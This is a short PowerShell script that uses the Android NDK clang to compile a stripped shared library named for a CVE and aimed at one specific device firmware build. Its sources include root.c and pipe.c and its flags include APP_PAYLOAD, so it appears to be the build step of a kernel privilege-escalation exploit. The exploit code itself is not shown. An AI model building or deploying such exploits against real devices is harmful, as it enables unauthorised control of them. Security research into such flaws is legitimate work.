param(
    [string]$NDK = "E:\Programs\android-ndk-r29"
)

$ErrorActionPreference = "Stop"

$Clang = "$NDK\toolchains\llvm\prebuilt\windows-x86_64\bin\aarch64-linux-android35-clang.exe"
if (-not (Test-Path $Clang)) {
    # Fallback to clang without API suffix
    $Clang = "$NDK\toolchains\llvm\prebuilt\windows-x86_64\bin\clang.exe"
}

if (-not (Test-Path $Clang)) {
    Write-Error "Cannot find clang at: $NDK\toolchains\llvm\prebuilt\windows-x86_64\bin\aarch64-linux-android35-clang.exe"
}

Write-Host "[*] Using NDK Clang: $Clang"

$OutDir = "artifacts\dm1q-S9110ZCS8FZG1"
if (-not (Test-Path $OutDir)) {
    New-Item -ItemType Directory -Force -Path $OutDir | Out-Null
}

$OutFile = "$OutDir\cve-2026-43499-app.so"

$Sources = @(
    "src/main.c",
    "src/util.c",
    "src/slide_app.c",
    "src/fops.c",
    "src/pipe.c",
    "src/root.c",
    "src/preload.c"
)

$CompileArgs = @(
    "-target", "aarch64-linux-android35",
    "-DAPP_PAYLOAD=1",
    "-fPIC",
    "-Oz",
    "-g0",
    "-fno-unwind-tables",
    "-fno-asynchronous-unwind-tables",
    "-ffunction-sections",
    "-fdata-sections",
    "-Wall",
    "-Wextra",
    "-Wno-unused-parameter",
    "-Wno-sign-compare",
    "-Isrc",
    '-DTARGET_HEADER="targets/dm1q-S9110ZCS8FZG1/target.h"',
    "-shared",
    "-pthread",
    "-Wl,--gc-sections",
    "-Wl,--icf=all",
    "-s",
    "-o", $OutFile
) + $Sources

Write-Host "[*] Compiling payload..."
& $Clang $CompileArgs

if ($LASTEXITCODE -ne 0) {
    Write-Error "[-] Compilation failed with exit code $LASTEXITCODE"
}

$Size = (Get-Item $OutFile).Length
Write-Host "[+] Successfully compiled: $OutFile"
Write-Host "[+] Binary size: $Size bytes"
Write-Host "[*] Please make sure support/targets-v3.json has size: $Size"
